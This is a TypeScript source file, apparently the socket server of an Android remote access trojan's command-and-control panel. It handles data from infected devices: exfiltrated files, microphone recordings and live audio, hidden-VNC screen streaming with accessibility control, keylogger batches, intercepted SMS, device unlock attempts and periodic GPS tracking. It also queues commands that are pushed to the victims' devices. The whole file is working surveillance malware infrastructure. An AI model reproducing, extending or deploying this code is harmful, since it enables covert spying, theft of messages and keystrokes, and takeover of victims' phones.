          if (data.buffer.length > MAX_SINGLE_BUFFER_SIZE * 1.34) { log.warn(`Socket: File buffer too large: ${id}`); return; }
          const buffer = Buffer.from(data.buffer, 'base64');
          await this.saveFileToDb(id, 'download', buffer, data.name || 'download');
          await dbHelpers.addLog('DATA', 'FILES', `File downloaded from ${id}: ${data.name}`, JSON.stringify({ size: buffer.length }));
          await this.markCommandResponded(id, CMD.FILES, `Downloaded: ${data.name}`);
          await broadcastData('files');
        } else if (data.type === 'download_start') {
          if (!this.validateTransferStart(data.totalChunks, data.totalSize)) { log.warn(`Socket: File transfer too large: ${id}`); return; }
          this.transfers.set(`${id}:${data.transferId}`, {
            transferId: data.transferId, name: data.name, path: data.path,
            channel: CMD.FILES, totalChunks: data.totalChunks, totalSize: data.totalSize,
            chunks: new Map(), receivedAt: Date.now(),
          });
          await this.broadcastToDeviceOwner(id, 'client:transfer', { id, transferId: data.transferId, name: data.name, totalChunks: data.totalChunks, totalSize: data.totalSize, progress: 0 });
        } else if (data.type === 'download_chunk') {
          const transferId = `${id}:${data.transferId}`;
          const transfer = this.transfers.get(transferId);
          if (transfer) {
            if (!this.validateTransferChunk(data.chunkData)) { log.warn(`Socket: File chunk too large: ${id}`); this.transfers.delete(transferId); return; }
            transfer.chunks.set(data.chunkIndex, Buffer.from(data.chunkData, 'base64'));
            const progress = Math.round((transfer.chunks.size / transfer.totalChunks) * 100);
            await this.broadcastToDeviceOwner(id, 'client:transfer', { id, transferId: data.transferId, name: transfer.name, totalChunks: transfer.totalChunks, totalSize: transfer.totalSize, progress });
            if (transfer.chunks.size === transfer.totalChunks) {
              await this.completeTransfer(id, transfer, 'download', 'FILES');
              await this.markCommandResponded(id, CMD.FILES, `Downloaded: ${transfer.name}`);
            }
          }
        } else if (data.type === 'download_end') {
          this.transfers.delete(`${id}:${data.transferId}`);
          if (data.error) {
            await dbHelpers.addLog('ERROR', 'FILES', `File transfer failed from ${id}: ${data.error}`);
            await this.markCommandResponded(id, CMD.FILES, `Transfer failed: ${data.error}`);
          }
        } else if (data.type === 'error') {
          const transferId = data.transferId ? `${id}:${data.transferId}` : null;
          if (transferId) this.transfers.delete(transferId);
          const errorMsg = data.error || 'Unknown file transfer error';
          await dbHelpers.addLog('ERROR', 'FILES', `File transfer error from ${id}: ${errorMsg}`, JSON.stringify({ path: data.path || '' }));
          await dbHelpers.setClientData(id, 'file_error', JSON.stringify({ error: errorMsg, path: data.path || '', timestamp: Date.now() }));
          await this.markCommandResponded(id, CMD.FILES, errorMsg);
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'files' });
        } else if (data.type === 'modify_result') {
          const success = data.success !== false;
          const summary = success
            ? `${data.action || 'modify'}: ${data.path || ''}`
            : `${data.action || 'modify'} failed: ${data.error || 'unknown'}`;
          await this.markCommandResponded(id, CMD.FILES, summary);
          if (!success) {
            await dbHelpers.addLog('ERROR', 'FILES', `File modify failed from ${id}: ${data.error}`, JSON.stringify({ action: data.action, path: data.path }));
          } else {
            await broadcastData('files');
          }
        } else if (data.type === 'push_result') {
          const success = data.success !== false;
          const summary = success ? `Pushed: ${data.path || ''}` : `Push failed: ${data.error || 'unknown'}`;
          await this.markCommandResponded(id, CMD.FILES, summary);
          if (success) {
            await broadcastData('files');
          } else {
            await dbHelpers.addLog('ERROR', 'FILES', `File push failed from ${id}: ${data.error}`, JSON.stringify({ path: data.path }));
          }
        } else if (data.type === 'upload_start' || data.type === 'upload_progress') {
          await this.broadcastToDeviceOwner(id, 'client:transfer', { id, transferId: data.transferId, name: data.name, totalSize: data.totalSize, progress: data.progress || 0 });
        } else if (data.type === 'upload_end') {
          await this.markCommandResponded(id, CMD.FILES, `Uploaded: ${data.name || 'file'}`);
        }
      } catch (err: unknown) { log.error(`Files: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.MIC, async (data: any) => {
      try {
        if (data.type === 'download_start') {
          if (!this.validateTransferStart(data.totalChunks, data.totalSize)) { log.warn(`Socket: Mic transfer too large: ${id}`); return; }
          this.transfers.set(`${id}:${data.transferId}`, {
            transferId: data.transferId, name: data.name || `recording_${Date.now()}.mp4`,
            channel: CMD.MIC, totalChunks: data.totalChunks, totalSize: data.totalSize,
            chunks: new Map(), receivedAt: Date.now(),
          });
          await this.broadcastToDeviceOwner(id, 'client:transfer', { id, transferId: data.transferId, name: data.name, totalChunks: data.totalChunks, totalSize: data.totalSize, progress: 0 });
        } else if (data.type === 'download_chunk') {
          const transferId = `${id}:${data.transferId}`;
          const transfer = this.transfers.get(transferId);
          if (transfer) {
            if (!this.validateTransferChunk(data.chunkData)) { log.warn(`Socket: Mic chunk too large: ${id}`); this.transfers.delete(transferId); return; }
            transfer.chunks.set(data.chunkIndex, Buffer.from(data.chunkData, 'base64'));
            const progress = Math.round((transfer.chunks.size / transfer.totalChunks) * 100);
            await this.broadcastToDeviceOwner(id, 'client:transfer', { id, transferId: data.transferId, name: transfer.name, totalChunks: transfer.totalChunks, totalSize: transfer.totalSize, progress });
            if (transfer.chunks.size === transfer.totalChunks) {
              await this.completeTransfer(id, transfer, 'recording', 'MIC');
              await this.markCommandResponded(id, CMD.MIC, 'Recording complete');
            }
          }
        } else if (data.type === 'download_end') {
          this.transfers.delete(`${id}:${data.transferId}`);
          if (data.error) {
            await dbHelpers.addLog('ERROR', 'MIC', `Mic transfer failed from ${id}: ${data.error}`);
            await this.markCommandResponded(id, CMD.MIC, `Transfer failed: ${data.error}`);
          }
        } else if (data.file) {
          if (typeof data.buffer !== 'string' || data.buffer.length === 0) return;
          if (data.buffer.length > MAX_SINGLE_BUFFER_SIZE * 1.34) { log.warn(`Socket: Mic buffer too large: ${id}`); return; }
          const buffer = Buffer.from(data.buffer, 'base64');
          await this.saveFileToDb(id, 'recording', buffer, data.name || `recording_${Date.now()}.mp4`);
          await dbHelpers.addLog('DATA', 'MIC', `Recording from ${id}`, JSON.stringify({ size: buffer.length, name: data.name }));
          await this.markCommandResponded(id, CMD.MIC, 'Recording received');
          await broadcastData('mic');
        } else if (data.streamAudio === true) {
          if (data.status === 'streaming' || data.status === 'stopped') {
            await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'mic_status', streamStatus: data.status });
            if (data.status === 'streaming') {
              await this.markCommandResponded(id, CMD.MIC, 'Stream started');
            } else {
              await this.markCommandResponded(id, CMD.MIC, 'Stream stopped');
            }
          } else if (typeof data.buffer === 'string') {
            if (data.buffer.length > MAX_SINGLE_BUFFER_SIZE * 1.34) return;
            await this.broadcastToDeviceOwnerBinary(id, 'client:mic_stream', { id, timestamp: data.timestamp }, Buffer.from(data.buffer, 'base64'));
          }
        } else if (data.status) {
          await dbHelpers.addLog('DATA', 'MIC', `Mic status from ${id}: ${data.status}`, JSON.stringify({ duration: data.duration }));
          await this.markCommandResponded(id, CMD.MIC, data.status);
          const statusData = data.status === 'stopped' || data.status === 'error'
            ? null
            : { status: data.status, duration: data.duration, timestamp: Date.now() };
          await dbHelpers.setClientData(id, 'mic_status', JSON.stringify(statusData));
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'mic_status', status: data.status, duration: data.duration });
        } else if (data.error) {
          await dbHelpers.addLog('ERROR', 'MIC', `Mic error from ${id}: ${data.message || data.error}`);
          await this.markCommandResponded(id, CMD.MIC, data.message || data.error);
          await dbHelpers.setClientData(id, 'mic_status', JSON.stringify(null));
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'mic_status', status: 'error', error: data.message || data.error });
        }
      } catch (err: unknown) { log.error(`Mic: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.HVNC, async (data: any, binary?: Buffer) => {
      try {
        if (!data || !data.type) return;
        if (binary && typeof binary === 'string') {
          log.warn(`HVNC non-binary: ${id}: string`);
          return;
        }
        if (binary && binary.length > MAX_HVNC_BINARY_SIZE) {
          log.warn(`HVNC too large: ${id}: ${binary.length} bytes, max ${MAX_HVNC_BINARY_SIZE}) - dropping`);
          return;
        }
        if (data.type === 'chunk') {
          const declaredTotal = Number(data.totalSize) || 0;
          const declaredChunks = Number(data.totalChunks) || 0;
          if (declaredTotal > MAX_HVNC_TOTAL_SIZE || declaredChunks > MAX_HVNC_CHUNKS_PER_FRAME) {
            log.warn(`HVNC chunked too large: ${id}: total=${declaredTotal} chunks=${declaredChunks} - dropping`);
            return;
          }
        }
        if (data.type !== 'status' && data.type !== 'input_ack') {
          const now = Date.now();
          const r = this.hvncRate.get(id) ?? { count: 0, windowStart: now };
          if (now - r.windowStart > 1000) { r.count = 0; r.windowStart = now; }
          if (++r.count > HVNC_RATE_LIMIT_PER_SEC) {
            this.hvncRate.set(id, r);
            return;
          }
          this.hvncRate.set(id, r);
        }
        switch (data.type) {
          case 'config':
            if (!binary || binary.length === 0) {
              log.warn(`HVNC no config: ${id}`);
              await this.broadcastToDeviceOwner(id, 'client:hvnc', { id, type: 'status', status: 'error: no codec config received' });
              return;
            }
            await this.broadcastToDeviceOwnerBinary(id, 'client:hvnc', { id, type: 'config', width: data.width, height: data.height, fps: data.fps, timestamp: data.timestamp }, binary);
            break;
          case 'frame':
            await this.broadcastToDeviceOwnerBinary(id, 'client:hvnc', { id, type: 'frame', timestamp: data.timestamp, pts: data.pts, keyframe: data.keyframe === true, width: data.width, height: data.height, size: data.size }, binary);
            break;
          case 'chunk':
            await this.broadcastToDeviceOwnerBinary(id, 'client:hvnc', { id, type: 'chunk', transferId: data.transferId, chunkIndex: data.chunkIndex, totalChunks: data.totalChunks, totalSize: data.totalSize, pts: data.pts, keyframe: data.keyframe === true, timestamp: data.timestamp }, binary);
            break;
          case 'status':
            await this.broadcastToDeviceOwner(id, 'client:hvnc', { id, type: 'status', status: data.status, streaming: data.streaming, width: data.width, height: data.height, accessibilityEnabled: data.accessibilityEnabled, accessibilityConnected: data.accessibilityConnected, projectionReady: data.projectionReady, codec: data.codec });
            if (data.status && data.status !== 'streaming') {
              await dbHelpers.addLog('DATA', 'HVNC', `HVNC status from ${id}: ${data.status}`);
              await this.markCommandResponded(id, CMD.HVNC, data.status);
            }
            break;
          case 'input_ack':
            await this.broadcastToDeviceOwner(id, 'client:hvnc', { id, type: 'input_ack', completed: data.completed === true, timestamp: data.timestamp });
            break;
        }
      } catch (err: unknown) { log.error(`HVNC: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.INSPECTOR, async (data: any) => {
      try {
        if (!data || !data.type) return;
        await this.broadcastToDeviceOwner(id, 'client:inspector', { id, ...data });
        if (data.type === 'announcement') {
          await dbHelpers.addLog('DATA', 'INSPECTOR', `Announcement from ${id}: ${data.announcement}`);
        } else if (data.type === 'error' || data.type === 'action_error' || data.type === 'screenshot_error') {
          await dbHelpers.addLog('ERROR', 'INSPECTOR', `Inspector error from ${id}: ${data.error || data.type}`);
          await this.markCommandResponded(id, CMD.INSPECTOR, data.error || data.type);
        } else if (data.type === 'tree' || data.type === 'screenshot' || data.type === 'action_result' || data.type === 'status') {
          await this.markCommandResponded(id, CMD.INSPECTOR, data.type);
        }
      } catch (err: unknown) { log.error(`Inspector: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.KEYLOGGER, async (data: any, ack?: (r: any) => void) => {
      try {
        if (!data) return;
        await this.broadcastToDeviceOwner(id, 'client:keylogger', { id, ...data });
        if (data.type === 'batch') {
          await dbHelpers.addLog('DATA', 'KEYLOGGER', `Keylogger batch from ${id} (${data.keystrokes?.length || 0} entries)`);
        } else if (data.type === 'error') {
          await this.markCommandResponded(id, CMD.KEYLOGGER, data.error || 'error');
        } else {
          await this.markCommandResponded(id, CMD.KEYLOGGER, data.type);
        }
      } catch (err: unknown) { log.error(`Keylogger: ${err instanceof Error ? err.message : String(err)}`); }
      finally { if (ack) ack({ ok: true }); }
    });
    socket.on(CMD.SMS_PUSH, async (data: any) => {
      try {
        if (!data) return;
        await this.broadcastToDeviceOwner(id, 'client:sms_push', { id, ...data });
        const sender = String(data.sender || data.address || 'unknown');
        const body = String(data.smsBody || data.body || data.message || '');
        const rawTs = data.timestamp || data.date || Date.now();
        const dateStr = typeof rawTs === 'number' ? new Date(rawTs).toISOString() : String(rawTs);
        const incomingEntry = { address: sender, body, date: dateStr, type: 1 };
        try {
          const smsData = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'sms'));
          if (Array.isArray(smsData)) {
            smsData.unshift(incomingEntry);
            if (smsData.length > 500) smsData.splice(500);
            await dbHelpers.setClientData(id, 'sms', JSON.stringify(smsData));
          }
        } catch (persistErr: unknown) {
          log.error(`SMS persist failed: ${id}: ${persistErr instanceof Error ? persistErr.message : String(persistErr)}`);
        }
        await dbHelpers.addLog('DATA', 'SMS_PUSH', `Incoming SMS from ${sender}`, JSON.stringify({ body: body.slice(0, 80) }));
        await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'sms' });
      } catch (err: unknown) { log.error(`SMS push: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.DEVICE_UNLOCK, async (data: any) => {
      try {
        if (!data) return;
        await this.broadcastToDeviceOwner(id, 'client:device_unlock', { id, ...data });
        await this.markCommandResponded(id, CMD.DEVICE_UNLOCK, data.type || 'unlock_attempted');
      } catch (err: unknown) { log.error(`Unlock: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on('cmd_error', async (data: any) => {
      try {
        if (!data) return;
        const errorMsg = String(data.error || data.message || 'Unknown device error');
        const cmdId = data.cmdId ? String(data.cmdId) : null;
        log.warn(`Cmd error: ${id}: ${errorMsg}`);
        await dbHelpers.addLog('ERROR', 'COMMAND', `Cmd error: ${id}: ${errorMsg}`, JSON.stringify({ cmdId }));
        if (cmdId) {
          await this.broadcastToDeviceOwner(id, 'client:command', { id, commandId: cmdId, status: 'error', dataType: 'unknown', error: errorMsg });
          try { await dbHelpers.updateCommandStatus(cmdId, 'failed'); } catch { }
        } else {
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'error', error: errorMsg });
        }
      } catch (err: unknown) { log.error(`CmdError: ${err instanceof Error ? err.message : String(err)}`); }
    });
  }

  send(clientId: string, cmd: CmdType, params: Record<string, unknown> = {}): { sent: boolean; commandId: string } {
    const commandId = crypto.randomUUID();
    const socket = this.sockets.get(clientId);
    const paramsForDb = JSON.stringify(params);
    const truncatedParams = paramsForDb.length > 1000 ? paramsForDb.substring(0, 1000) + '...' : paramsForDb;
    if (socket) {
      const { type: _t, cmdId: _c, timestamp: _ts, ...safeParams } = params;
      socket.emit('order', { ...safeParams, type: cmd, cmdId: commandId, timestamp: Date.now() });
      const logParams = { commandId, ...safeParams };
      const logStr = JSON.stringify(logParams);
      void (async () => {
        try {
          await dbHelpers.createCommand(commandId, clientId, cmd, truncatedParams);
          await dbHelpers.updateCommandStatus(commandId, 'delivered');
          await this.broadcastToDeviceOwner(clientId, 'client:command', { id: clientId, commandId, status: 'delivered', dataType: CMD_TO_DATA_TYPE[cmd] });
          await dbHelpers.addLog('COMMAND', 'SOCKET', `Command ${cmd} sent to ${clientId}`, logStr.length > 1000 ? logStr.substring(0, 1000) + '...' : logStr);
        } catch (err: unknown) {
          log.error(`Socket send db error: ${err instanceof Error ? err.message : String(err)}`);
        }
      })();
      return { sent: true, commandId };
    } else {
      const { type: _t2, cmdId: _c2, timestamp: _ts2, ...safeParams2 } = params;
      const queueLogStr = JSON.stringify({ commandId, ...safeParams2 });
      void (async () => {
        try {
          await dbHelpers.createCommand(commandId, clientId, cmd, truncatedParams);
          await this.queueCommand(clientId, cmd, params, commandId);
          await dbHelpers.addLog('COMMAND', 'QUEUE', `Command ${cmd} queued for ${clientId}`, queueLogStr.length > 1000 ? queueLogStr.substring(0, 1000) + '...' : queueLogStr);
        } catch (err: unknown) {
          log.error(`Socket queue db error: ${err instanceof Error ? err.message : String(err)}`);
        }
      })();
      return { sent: false, commandId };
    }
  }

  private async queueCommand(clientId: string, cmd: CmdType, params: Record<string, unknown>, commandId?: string): Promise<void> {
    let queue: any[] = [];
    try { queue = JSON.parse(await dbHelpers.getOrCreateClientData(clientId, 'queue')) || []; } catch { queue = []; }
    const { type: _t, cmdId: _c, timestamp: _ts, ...safeParams } = params;
    queue.push({ ...safeParams, type: cmd, cmdId: commandId || crypto.randomUUID(), timestamp: Date.now() });
    await dbHelpers.setClientData(clientId, 'queue', JSON.stringify(queue));
  }

  private async runQueuedCommands(clientId: string): Promise<void> {
    let queue: any[] = [];
    try { queue = JSON.parse(await dbHelpers.getOrCreateClientData(clientId, 'queue')) || []; } catch { queue = []; }
    if (queue.length === 0) return;
    const socket = this.sockets.get(clientId);
    if (!socket) return;
    let delivered = 0;
    const remaining = [...queue];
    while (remaining.length > 0) {
      if (!socket.connected) break;
      const cmd = remaining.shift()!;
      const { cmdId, type, timestamp, ...params } = cmd;
      socket.emit('order', { type, ...params, cmdId, timestamp });
      if (cmdId) {
        await dbHelpers.updateCommandStatus(cmdId, 'delivered');
        const cmdType = type as CmdType;
        await this.broadcastToDeviceOwner(clientId, 'client:command', {
          id: clientId,
          commandId: cmdId,
          status: 'delivered',
          dataType: CMD_TO_DATA_TYPE[cmdType] || 'unknown',
        });
      }
      delivered++;
      await dbHelpers.setClientData(clientId, 'queue', JSON.stringify(remaining));
    }
    if (delivered > 0) {
      await dbHelpers.addLog('COMMAND', 'QUEUE', `Ran ${delivered} queued commands for ${clientId}` +
        (remaining.length > 0 ? ` (${remaining.length} remaining - socket disconnected)` : ''));
    }
  }

  setGps(clientId: string, interval: number): void {
    const oldTimer = this.gpsTimers.get(clientId);
    if (oldTimer) { clearInterval(oldTimer); this.gpsTimers.delete(clientId); }
    void (async () => {
      try {
        const d = getDb();
        const existing = await d.select({ id: clients.id }).from(clients).where(eq(clients.id, clientId)).limit(1);
        if (!existing[0]) {
          log.warn(`setGps: client ${clientId} not found`);
          return;
        }
        await d.update(clients).set({ gpsInterval: interval }).where(eq(clients.id, clientId));
        if (interval > 0) {
          if (this.sockets.has(clientId)) {
            this.send(clientId, CMD.LOCATION);
          }
          const timer = setInterval(() => {
            if (this.sockets.has(clientId)) {
              this.send(clientId, CMD.LOCATION);
            }
          }, interval * 1000);
          this.gpsTimers.set(clientId, timer);
        }
      } catch (err: unknown) {
        log.error(`setGps error: ${err instanceof Error ? err.message : String(err)}`);
      }
    })();
  }

  private async restoreGpsPolling(clientId: string): Promise<void> {
    const d = getDb();
    const rows = await d.select({ gpsInterval: clients.gpsInterval }).from(clients).where(eq(clients.id, clientId)).limit(1);
    const client = rows[0];
    if (client && client.gpsInterval != null && client.gpsInterval > 0) this.setGps(clientId, client.gpsInterval);
  }
  getOnlineCount(): number { return this.sockets.size; }
  isClientConnected(clientId: string): boolean { return this.sockets.has(clientId); }
  getIO(): SocketIOServer { return this.io; }
  broadcast(event: string, data: any): void { this.io.to('admin').emit(event, data); }
  sendToUser(userId: string, event: string, data: any): void { this.io.to(`user:${userId}`).emit(event, data); }
  invalidateDeviceOwner(deviceId: string): void {
    this.deviceOwners.delete(deviceId);
    this.hvncRate.delete(deviceId);
  }

  async broadcastToDeviceOwner(deviceId: string, event: string, data: any): Promise<void> {
    const ownerId = this.deviceOwners.get(deviceId) ?? await dbHelpers.getDeviceOwnerId(deviceId);
    if (ownerId && !this.deviceOwners.has(deviceId)) this.deviceOwners.set(deviceId, ownerId);
    if (ownerId) {
      this.io.to('admin').to(`user:${ownerId}`).emit(event, data);
    } else {
      this.io.to('admin').emit(event, data);
    }
  }

  async broadcastToDeviceOwnerBinary(deviceId: string, event: string, meta: any, binary?: Buffer): Promise<void> {
    if (!binary) return;
    const ownerId = this.deviceOwners.get(deviceId) ?? await dbHelpers.getDeviceOwnerId(deviceId);
    if (ownerId && !this.deviceOwners.has(deviceId)) this.deviceOwners.set(deviceId, ownerId);
    if (ownerId) {
      this.io.to('admin').to(`user:${ownerId}`).emit(event, meta, binary);
    } else {
      this.io.to('admin').emit(event, meta, binary);
    }
  }

  cleanupStaleTransfers(): void {
    const now = Date.now();
    for (const [transferId, transfer] of this.transfers) {
      if (now - transfer.receivedAt > 10 * 60 * 1000) this.transfers.delete(transferId);
    }
  }

  async cleanupStaleClients(): Promise<number> {
    const d = getDb();
    const cutoff = new Date(Date.now() - 30 * 24 * 60 * 60 * 1000).toISOString();
    const deletedRows = await d.delete(clients)
      .where(and(eq(clients.online, false), lt(clients.lastSeen, cutoff)))
      .returning({ id: clients.id });
    return deletedRows.length;
  }

  disconnectClient(clientId: string): void {
    const socket = this.sockets.get(clientId);
    if (socket) {
      socket.removeAllListeners('disconnect');
      socket.disconnect(true);
    }
    this.sockets.delete(clientId);
    this.deviceOwners.delete(clientId);
    this.hvncRate.delete(clientId);
    const timer = this.gpsTimers.get(clientId);
    if (timer) { clearInterval(timer); this.gpsTimers.delete(clientId); }
    for (const [transferId, transfer] of this.transfers) {
      if (transferId.startsWith(clientId + ':')) this.transfers.delete(transferId);
    }
    void (async () => {
      try {
        const d = getDb();
        await d.update(clients).set({ online: false, lastSeen: new Date().toISOString() }).where(eq(clients.id, clientId));
        this.io.to('admin').emit('client:disconnect', { id: clientId });
        const forceOwnerId = await dbHelpers.getDeviceOwnerId(clientId);
        if (forceOwnerId) this.io.to(`user:${forceOwnerId}`).emit('client:disconnect', { id: clientId });
      } catch (err: unknown) {
        log.error(`disconnectClient db error: ${err instanceof Error ? err.message : String(err)}`);
      }
    })();
  }

  shutdown(): void {
    for (const [, timer] of this.gpsTimers) clearInterval(timer);
    this.gpsTimers.clear();
    this.transfers.clear();
    this.deviceOwners.clear();
    this.hvncRate.clear();
    this.io.close();
  }
}

export const socketService = new SocketService();
